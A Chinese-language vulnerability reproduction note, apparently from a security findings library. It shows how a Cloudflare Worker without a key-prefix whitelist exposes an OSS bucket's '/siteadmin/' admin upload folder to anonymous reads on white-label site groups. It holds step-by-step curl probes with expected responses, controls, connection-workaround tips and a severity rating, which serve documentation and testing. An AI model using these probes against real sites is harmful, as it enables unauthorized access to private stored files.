# Cloudflare Worker 前缀不设白名单 → 后台素材桶对象匿名可读

## 0. 适用面
站点用 Cloudflare Worker 把「URL 路径」直接当作后端 OSS 的对象键（响应头出现 `x-oss-object-type` / `x-oss-request-id` / `x-oss-storage-class` 即为直通标志）。
缺陷点不是某个前缀被放行，而是 **Worker 对键前缀完全没有白名单/映射表**：把 `/siteadmin/`（后台素材桶目录）原样透传到站点桶 `{$WG_BUCKET_SITE$}`，于是后台上传目录变成公网匿名可读面。
典型出现在 pig4cloud / WG-lobby 系站群白标站。

## 1. 前置
- 目标可达（Cloudflare 前置），**无需账号 / Cookie / Token / 签名**，全程只读 GET。
- 对象键必须真实：从前端 bundle、`/fapage/sd/<host>.json`、`/cocos/config_data.json` 解密快照，或页面里出现的图片 URL 里取。**不要盲猜键名**。
- 本机有 HTTP 代理时一律 `--noproxy '*'`；Cloudflare 边缘建议 `--http1.1`；串行发、加唯一 `?_cb=`、间隔 ≥1.5s。

## 2. 复现

```bash
T=https://<TARGET>
UA="$ARTEX_UA"
CB=$(date +%s%N)

# ① 后台静态构建产物目录（最稳的一条）
curl -sS --http1.1 --noproxy '*' -A "$UA" -D h1.hdr -o b1.bin \
  "$T/siteadmin/bank/<已知png>?_cb=$CB"
# 期望：
#   HTTP 200
#   Content-Type: image/png
#   ETag: "<hex>"
#   Last-Modified: <构建日期>
#   x-oss-object-type: Normal
#   x-oss-storage-class: Standard
#   x-oss-request-id: <每次不同>
#   body 前 8 字节 89504e470d0a1a0a

# ② 后台运营上传目录（证明不限于静态构建产物）
curl -sS --http1.1 --noproxy '*' -A "$UA" -D h2.hdr -o b2.bin \
  "$T/siteadmin/upload/img/<已知键>?_cb=$CB"
# 期望 200 + PNG，Last-Modified 应晚于站点构建时间

# ③ 完整性对账：本地 md5 必须等于 Content-MD5(base64 → hex)
md5sum b1.bin
# ETag 通常 == md5（非分片上传对象）

# ④ 边界：目录形不枚举
curl -sS --http1.1 --noproxy '*' -A "$UA" -D h3.hdr -o b3.bin "$T/siteadmin/"
curl -sS --http1.1 --noproxy '*' -A "$UA" -D h4.hdr -o b4.bin "$T/siteadmin/upload/img/"
# 期望 404 + Content-Length: 310 + x-oss-meta-version: v7.6.53 + md5=efc88b8cf48643a977dee8ebee5aae3e

# ⑤ 阴性对照：换一个白名单前缀下的不存在键，落到同一兜底
curl -sS --http1.1 --noproxy '*' -A "$UA" -D h5.hdr -o b5.bin \
  "$T/hall/__nope_$CB.png?_cb=$CB"
# 期望同上 310B / 同 md5 → 证明 Worker 对「不存在的键」是统一兜底，不是泛化 200

# ⑥ 阳性对照：已知存在的静态资源
curl -sS --http1.1 --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$T/js/index-<hash>.js"
```

## 3. 判据（缺一不算）
1) HTTP 200 + `Content-Type: image/png|image/jpeg|...`，body 有正确魔数（PNG `89504e470d0a1a0a`，JPEG `ffd8ff`）。
2) 响应带 OSS 原生头：`x-oss-object-type: Normal`、`x-oss-storage-class: Standard`、每次不同的 `x-oss-request-id` → 内容来自桶而非 SPA/兜底页。
3) `ETag`/`Content-MD5` 与本地 md5 对得上 → 是完整真实对象，不是缓存/代理拼接。
4) 多条不同键的 md5 互异 → 排除了「同一张图回给所有键」的假阳性。
5) 阴性对照成立：未知键与目录形都是 310B 同 md5 兜底；阳性对照的静态资源字节数稳定。
6) `/siteadmin/` 本属后台目录，而它出现在公网匿名 200 面 → 缺陷成立。

## 4. 失败时的常见原因
- **拿到 310B**：键不存在或拼错。必须用快照/bundle 里确实出现过的键。
- **拿到 3375B 左右的 HTML**：命中 SPA 兜底（UA/路径分支不同），不是 OSS 对象；换真键或把 UA 换成浏览器 UA。
- **代理页 / TLS EOF / RST**：`--noproxy '*'`、`--http1.1`、降频重试；部分 CF 边缘按 TLS 指纹断连时改用 Node http2 客户端。
- **所有前缀都 404**：该站 Worker 只映射了少数前缀，换 `/hall/`、`/fapage/sd/` 观察响应头是否出现 `x-oss-*` 再判定。
- 目录形 200 但 body 是 XML `ListBucketResult`：说明桶允许公开列举，属于更严重的情况，按桶级泄露单独记。

## 5. 影响与定级
Worker 层无前缀白名单 ⇒ 站点域名成为整个后端站点桶的匿名读取入口，后台后续上传的素材、附件、可能被误放桶内的敏感文件都可按已知键套取，且绕开了原始 `oss-accelerate.aliyuncs.com` 域名的访问边界。
本次读到的均为图标、旗帜、银行 logo、社群二维码等文宣素材，未读到用户数据 ⇒ 定 **medium**（结构性缺陷，影响力取决于桶内实际内容；一旦桶里有用户上传/KYC 类对象应上调 high）。

## 6. 关联
同目标同机制的另一面（畸形键触发 OSS XML 错误体回显 HostId/ObjectName）见同库 `cf-worker-hall-oss-error-passthrough-hostid-leak`；本站群前端硬编码 AES 密钥解配置见 `pig4cloud-fapage-sd-json-aes128ecb-hardcoded-key-decrypt`。